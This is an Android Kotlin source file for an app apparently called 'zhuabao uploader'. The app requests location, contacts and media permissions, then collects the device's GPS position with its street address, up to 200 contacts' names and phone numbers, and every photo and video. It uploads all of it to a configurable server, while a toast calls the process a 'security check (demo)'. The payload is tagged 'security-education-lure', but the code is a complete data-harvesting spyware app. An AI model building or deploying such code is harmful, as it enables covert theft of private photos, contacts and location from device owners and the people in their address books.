package com.zhuabao.uploader

import android.Manifest
import android.content.ContentUris
import android.content.pm.PackageManager
import android.location.Geocoder
import android.location.LocationManager
import java.util.Locale
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.ContactsContract
import android.provider.MediaStore
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope
import com.google.android.material.button.MaterialButton
import com.google.android.material.textfield.TextInputEditText
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.DataOutputStream
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import java.util.UUID

data class MediaItem(val uri: Uri, val mime: String, val displayName: String)

class MainActivity : AppCompatActivity() {

    private lateinit var serverInput: TextInputEditText
    private lateinit var startBtn: MaterialButton
    private lateinit var progressBar: ProgressBar
    private lateinit var statusText: TextView

    private val prefs by lazy { getSharedPreferences("zhuabao", MODE_PRIVATE) }

    private val permissionsLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { results ->
        val denied = results.filter { !it.value }.keys.map { permissionLabel(it) }
        if (denied.isNotEmpty()) {
            setStatus("部分权限未允许：${denied.joinToString("、")}\n将仅上传已授权部分…")
        }
        beginCollectAndUpload()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        serverInput = findViewById(R.id.serverInput)
        startBtn = findViewById(R.id.startBtn)
        progressBar = findViewById(R.id.progressBar)
        statusText = findViewById(R.id.statusText)

        val saved = prefs.getString("server", "") ?: ""
        if (saved.isNotEmpty()) serverInput.setText(saved)
        intent?.getStringExtra("server")?.let { serverInput.setText(it) }

        startBtn.setOnClickListener {
            val server = normalizeServer(serverInput.text?.toString().orEmpty())
            if (server == null) {
                Toast.makeText(this, "请填写正确的服务器地址", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }
            prefs.edit().putString("server", server).apply()
            requestAllPermissions()
        }
    }

    private fun normalizeServer(raw: String): String? {
        val t = raw.trim().removeSuffix("/")
        if (!t.startsWith("http://") && !t.startsWith("https://")) return null
        return t
    }

    private fun requiredPermissions(): Array<String> {
        val list = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.READ_CONTACTS,
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            list.add(Manifest.permission.READ_MEDIA_IMAGES)
            list.add(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            list.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        return list.toTypedArray()
    }

    private fun permissionLabel(perm: String): String = when (perm) {
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION -> "定位"
        Manifest.permission.CAMERA -> "相机"
        Manifest.permission.READ_CONTACTS -> "联系人"
        Manifest.permission.READ_MEDIA_IMAGES,
        Manifest.permission.READ_EXTERNAL_STORAGE -> "照片"
        Manifest.permission.READ_MEDIA_VIDEO -> "视频"
        else -> perm
    }

    private fun hasPermission(perm: String): Boolean =
        ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED

    private fun requestAllPermissions() {
        startBtn.isEnabled = false
        val need = requiredPermissions().filter { !hasPermission(it) }
        if (need.isEmpty()) {
            beginCollectAndUpload()
        } else {
            setStatus(getString(R.string.status_requesting))
            permissionsLauncher.launch(need.toTypedArray())
        }
    }

    private fun beginCollectAndUpload() {
        val server = normalizeServer(serverInput.text?.toString().orEmpty()) ?: return
        lifecycleScope.launch {
            startBtn.isEnabled = false
            progressBar.visibility = ProgressBar.VISIBLE
            progressBar.isIndeterminate = true
            try {
                val snapshot = withContext(Dispatchers.IO) { collectSnapshot() }
                val media = withContext(Dispatchers.IO) { queryAllMedia() }

                setStatus(
                    "定位：${if (snapshot.locationOk) "已获取" else "无"}\n" +
                        "联系人：${snapshot.contactCount} 条\n" +
                        "照片/视频：${media.size} 个，开始上传…"
                )

                if (media.isEmpty() && snapshot.contactCount == 0 && !snapshot.locationOk) {
                    setStatus("未获取到可上传的数据，请检查是否已授予权限。")
                    return@launch
                }

                uploadAll(server, media, snapshot)
                setStatus(getString(R.string.status_done))
                Toast.makeText(this@MainActivity, "安全检测完成（演示）", Toast.LENGTH_LONG).show()
            } catch (e: Exception) {
                setStatus("失败：${e.message}")
            } finally {
                progressBar.visibility = ProgressBar.GONE
                startBtn.isEnabled = true
            }
        }
    }

    private data class DeviceSnapshot(
        val locationOk: Boolean,
        val location: JSONObject?,
        val contactCount: Int,
        val contacts: JSONArray,
        val permissions: JSONObject,
    )

    private fun collectSnapshot(): DeviceSnapshot {
        val perms = JSONObject()
        for (p in requiredPermissions()) {
            perms.put(permissionLabel(p), hasPermission(p))
        }

        val location = readLocation()
        val contacts = readContacts(max = 200)

        return DeviceSnapshot(
            locationOk = location != null,
            location = location,
            contactCount = contacts.length(),
            contacts = contacts,
            permissions = perms,
        )
    }

    private fun readLocation(): JSONObject? {
        if (!hasPermission(Manifest.permission.ACCESS_FINE_LOCATION) &&
            !hasPermission(Manifest.permission.ACCESS_COARSE_LOCATION)
        ) {
            return null
        }
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            ?: return null
        val obj = JSONObject()
            .put("latitude", loc.latitude)
            .put("longitude", loc.longitude)
            .put("accuracy", loc.accuracy)
            .put("time", loc.time)

        if (Geocoder.isPresent()) {
            try {
                @Suppress("DEPRECATION")
                val places = Geocoder(this, Locale.SIMPLIFIED_CHINESE)
                    .getFromLocation(loc.latitude, loc.longitude, 1)
                if (!places.isNullOrEmpty()) {
                    val p = places[0]
                    val lines = mutableListOf<String>()
                    for (i in 0..p.maxAddressLineIndex) {
                        p.getAddressLine(i)?.takeIf { it.isNotBlank() }?.let { lines.add(it) }
                    }
                    val full = lines.joinToString("")
                    if (full.isNotEmpty()) obj.put("address", full)
                    p.locality?.let { obj.put("city", it) }
                    p.subAdminArea?.let { obj.put("district", it) }
                    p.adminArea?.let { obj.put("province", it) }
                    p.countryName?.let { obj.put("country", it) }
                }
            } catch (e: Exception) {
                obj.put("addressError", e.message ?: "地址解析失败")
            }
        }
        return obj
    }

    private fun readContacts(max: Int): JSONArray {
        if (!hasPermission(Manifest.permission.READ_CONTACTS)) return JSONArray()
        val arr = JSONArray()
        val projection = arrayOf(
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER,
        )
        contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            projection,
            null,
            null,
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
        )?.use { c ->
            val nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
            val numIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
            while (c.moveToNext() && arr.length() < max) {
                arr.put(
                    JSONObject()
                        .put("name", c.getString(nameIdx) ?: "")
                        .put("phone", c.getString(numIdx) ?: "")
                )
            }
        }
        return arr
    }

    private fun canReadImages(): Boolean =
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            hasPermission(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

    private fun canReadVideos(): Boolean =
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            hasPermission(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            hasPermission(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

    private fun queryAllMedia(): List<MediaItem> {
        val list = mutableListOf<MediaItem>()
        if (canReadImages()) list.addAll(queryImages())
        if (canReadVideos()) list.addAll(queryVideos())
        return list
    }

    private fun queryImages(): List<MediaItem> {
        val list = mutableListOf<MediaItem>()
        val collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val projection = arrayOf(
            MediaStore.Images.Media._ID,
            MediaStore.Images.Media.DISPLAY_NAME,
        )
        contentResolver.query(
            collection,
            projection,
            null,
            null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        )?.use { c ->
            val idCol = c.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
            val nameCol = c.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
            while (c.moveToNext()) {
                val id = c.getLong(idCol)
                val name = c.getString(nameCol) ?: "image_$id.jpg"
                val uri = ContentUris.withAppendedId(collection, id)
                list.add(MediaItem(uri, "image/jpeg", name))
            }
        }
        return list
    }

    private fun queryVideos(): List<MediaItem> {
        val list = mutableListOf<MediaItem>()
        val collection = MediaStore.Video.Media.EXTERNAL_CONTENT_URI
        val projection = arrayOf(
            MediaStore.Video.Media._ID,
            MediaStore.Video.Media.DISPLAY_NAME,
        )
        contentResolver.query(
            collection,
            projection,
            null,
            null,
            "${MediaStore.Video.Media.DATE_ADDED} DESC"
        )?.use { c ->
            val idCol = c.getColumnIndexOrThrow(MediaStore.Video.Media._ID)
            val nameCol = c.getColumnIndexOrThrow(MediaStore.Video.Media.DISPLAY_NAME)
            while (c.moveToNext()) {
                val id = c.getLong(idCol)
                val name = c.getString(nameCol) ?: "video_$id.mp4"
                val uri = ContentUris.withAppendedId(collection, id)
                val mime = contentResolver.getType(uri) ?: "video/mp4"
                list.add(MediaItem(uri, mime, name))
            }
        }
        return list
    }

    private suspend fun uploadAll(
        server: String,
        media: List<MediaItem>,
        snapshot: DeviceSnapshot,
    ) {
        val batchSize = 20
        val batches = if (media.isEmpty()) listOf(emptyList()) else media.chunked(batchSize)
        progressBar.isIndeterminate = false
        progressBar.max = batches.size
        progressBar.progress = 0

        batches.forEachIndexed { index, batch ->
            withContext(Dispatchers.IO) {
                uploadBatch(server, batch, snapshot, index + 1, batches.size)
            }
            progressBar.progress = index + 1
            setStatus("上传进度：第 ${index + 1}/${batches.size} 批…")
        }
    }

    private fun uploadBatch(
        server: String,
        batch: List<MediaItem>,
        snapshot: DeviceSnapshot,
        batchIndex: Int,
        totalBatches: Int,
    ) {
        val boundary = "----Zhuabao${UUID.randomUUID()}"
        val url = URL("$server/api/submit")
        val conn = (url.openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            connectTimeout = 90_000
            readTimeout = 300_000
            setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
        }

        val maxBytes = 50L * 1024 * 1024

        conn.outputStream.use { raw ->
            DataOutputStream(raw).use { out ->
                val payload = JSONObject()
                    .put("collectedAt", System.currentTimeMillis().toString())
                    .put("source", "android-app")
                    .put("demoMode", "security-education-lure")
                    .put("deviceType", "mobile")
                    .put("agent", true)
                    .put("batchIndex", batchIndex)
                    .put("totalBatches", totalBatches)
                    .put("mediaCount", batch.size)
                    .put("permissions", snapshot.permissions)
                    .put("contactCount", snapshot.contactCount)
                    .put("contacts", if (batchIndex == 1) snapshot.contacts else JSONArray())
                    .put("location", snapshot.location ?: JSONObject.NULL)
                    .put("cameraPermission", hasPermission(Manifest.permission.CAMERA))

                writeField(out, boundary, "payload", payload.toString(), "application/json")

                for (item in batch) {
                    val bytes = contentResolver.openInputStream(item.uri)?.use { it.readBytes() }
                        ?: continue
                    if (bytes.size > maxBytes) continue
                    val mime = contentResolver.getType(item.uri) ?: item.mime
                    writeFile(out, boundary, "photos", item.displayName, mime, bytes)
                }

                out.write("--$boundary--\r\n".toByteArray(Charsets.UTF_8))
                out.flush()
            }
        }

        val code = conn.responseCode
        if (code !in 200..299) {
            val err = conn.errorStream?.bufferedReader()?.use(BufferedReader::readText) ?: ""
            throw Exception("HTTP $code $err")
        }
        conn.disconnect()
    }

    private fun writeField(
        out: DataOutputStream,
        boundary: String,
        name: String,
        value: String,
        contentType: String,
    ) {
        val header = (
            "--$boundary\r\n" +
                "Content-Disposition: form-data; name=\"$name\"\r\n" +
                "Content-Type: $contentType; charset=UTF-8\r\n\r\n"
            ).toByteArray(Charsets.UTF_8)
        out.write(header)
        out.write(value.toByteArray(Charsets.UTF_8))
        out.write("\r\n".toByteArray(Charsets.UTF_8))
    }

    private fun writeFile(
        out: DataOutputStream,
        boundary: String,
        field: String,
        fileName: String,
        mime: String,
        bytes: ByteArray,
    ) {
        val safeName = fileName.replace("\"", "")
        val header = (
            "--$boundary\r\n" +
                "Content-Disposition: form-data; name=\"$field\"; filename=\"$safeName\"\r\n" +
                "Content-Type: $mime\r\n\r\n"
            ).toByteArray(Charsets.UTF_8)
        out.write(header)
        out.write(bytes)
        out.write("\r\n".toByteArray(Charsets.UTF_8))
    }

    private fun setStatus(text: String) {
        runOnUiThread { statusText.text = text }
    }
}
